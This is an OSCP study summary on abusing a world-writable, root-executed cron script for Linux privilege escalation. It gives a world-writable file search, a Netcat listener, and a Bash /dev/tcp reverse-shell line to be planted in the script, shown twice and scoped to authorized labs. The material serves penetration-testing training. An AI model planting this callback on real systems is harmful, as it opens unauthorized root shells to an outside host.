---
title: "Linux Weak Services — OSCP Study Summary"
clip: pwk-085
tags:
  - oscp/pwk-video
  - oscp/linux-weak-services
---
# Linux Weak Services — OSCP Study Summary

[← Windows Weak Services](084%20-%20Windows%20Weak%20Services%20%E2%80%94%20OSCP%20Study%20Summary.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Client-Side Attacks →](086%20-%20Client-Side%20Attacks%20%E2%80%94%20Identify%20Vulnerable%20Client%20Software.md)

**Search tags:** #oscp/clip/pwk-085 #oscp/bok/linux-privilege-escalation #oscp/linux-weak-services

## Contents

- [Summary](#summary)
- [Interpretation](#interpretation)
- [Exam workflow](#exam-workflow)
- [Commands](#commands)
- [References](#references)

## Summary

- [[03 - BOK Objective Study Guide#abuse-insecure-cron-jobs-to-escalate-privileges|Abuse insecure cron jobs to escalate privileges]]
- A writable cron script is an escalation lead only after confirming that your account can modify the exact file, the scheduled task runs as root, and the modified command executes.
- Search broadly for world-writable files, then inspect plausible scripts. Broad searches are noisy; pseudo-files and devices are not automatically useful findings.
- Verify owner and permissions with `ls -l`, then establish the actual schedule and execution context. The PWK example is `/etc/cron.hourly/my-cleanup.sh`, root-owned and world-writable (`-rwxrwxrwx`).
- In the lab, the instructor adds a Bash `/dev/tcp` callback and catches it with a Netcat listener on port 443. Treat this as an authorized lab demonstration, not a universal payload.
- Also look for exposed credentials in user files, scripts, unattended installation files, and Group Policy configuration; validate any credential only where authorized.

## Interpretation

- **Connect permissions to execution context.** Write access alone is not privilege escalation; the privileged process must execute the file.
- **Use evidence before action.** Confirm exact path, owner, mode, schedule, and execution user. Do not assume a cron path or timing is universal.
- **Triage search results.** Inspect likely scripts/configuration and disregard noisy virtual filesystem results unless they lead to a concrete, validated issue.
- **Treat credential discovery as a separate lead.** Search likely files and locations, then use discovered credentials only within the authorized scope.
- **Verify identity after proof.** A callback proves a connection; `id` and `whoami` establish the resulting account for your notes and required proof.

## Exam workflow

1. **Search for world-writable files** from an authorized low-privilege shell. This broad scan can be noisy; identify plausible scripts/configuration for review.

   ```bash
   find / -perm -0002 ! -type l -ls 2>/dev/null
   ```

`-perm -0002` selects entries with the other-write bit; `! -type l` excludes symlinks; `-ls` prints metadata and path; `2>/dev/null` suppresses permission errors.

2. **Verify the candidate’s ownership and mode.** For the PWK lab path:

   ```bash
   ls -l /etc/cron.hourly/my-cleanup.sh
   ```

Check the mode and owner, then confirm your account’s effective write access (including any ACLs) and establish the actual scheduler and execution user. The directory name alone is not proof.

3. **Confirm the trigger and impact.** Inspect the relevant cron configuration and determine whether the script will run with elevated privileges. Use a safe, minimal proof consistent with the authorized exercise.

4. **Lab callback example (authorized lab only).** Start a listener on Kali, then use the callback line in the writable script and wait for its scheduled run. Replace the documentation IP with the authorized Kali address:

Kali listener:

   ```bash
   nc -lvnp 443
   ```

Bash line in the lab script:

   ```bash
   bash -i >& /dev/tcp/192.0.2.10/443 0>&1
   ```

Replace `192.0.2.10` with the reachable Kali/lab address. The address and port must match the listener.

5. **Verify and record the result.** In the resulting authorized shell:

   ```bash
   id
   whoami
   ```

Record the vulnerable path, permissions, execution context, and required proof. If no connection arrives, check the callback address/port, filtering, and schedule.

## Commands
**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use only against authorized targets. `/etc/cron.hourly/my-cleanup.sh` is the course lab path; `192.0.2.10:443` is a documentation callback to replace with your authorized lab listener address.

### Find world-writable files

```bash
find / -perm -0002 ! -type l -ls 2>/dev/null
```

### Inspect a candidate

```bash
ls -l /etc/cron.hourly/my-cleanup.sh
```

Shows owner, mode, and path metadata. Establish schedule and execution user separately.

### Review cron configuration

```bash
cat /etc/crontab
ls -la /etc/cron.hourly/
```

Review system cron configuration and the hourly directory; actual schedules and paths vary.

### Listener for the lab callback

```bash
nc -lvnp 443
```

### Bash callback line — isolated authorized lab only

```bash
bash -i >& /dev/tcp/192.0.2.10/443 0>&1
```

Replace `192.0.2.10` with the authorized listener address; the port must match. This requires Bash `/dev/tcp` support and scheduled execution.

### Verify session identity

```bash
id
whoami
```


## References

- [OffSec BOK](https://help.offsec.com/hc/en-us/articles/38543335188756-OSCP-Body-of-knowledge)
- [Current OSCP+ Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide)

[← Windows Weak Services](084%20-%20Windows%20Weak%20Services%20%E2%80%94%20OSCP%20Study%20Summary.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Client-Side Attacks →](086%20-%20Client-Side%20Attacks%20%E2%80%94%20Identify%20Vulnerable%20Client%20Software.md)
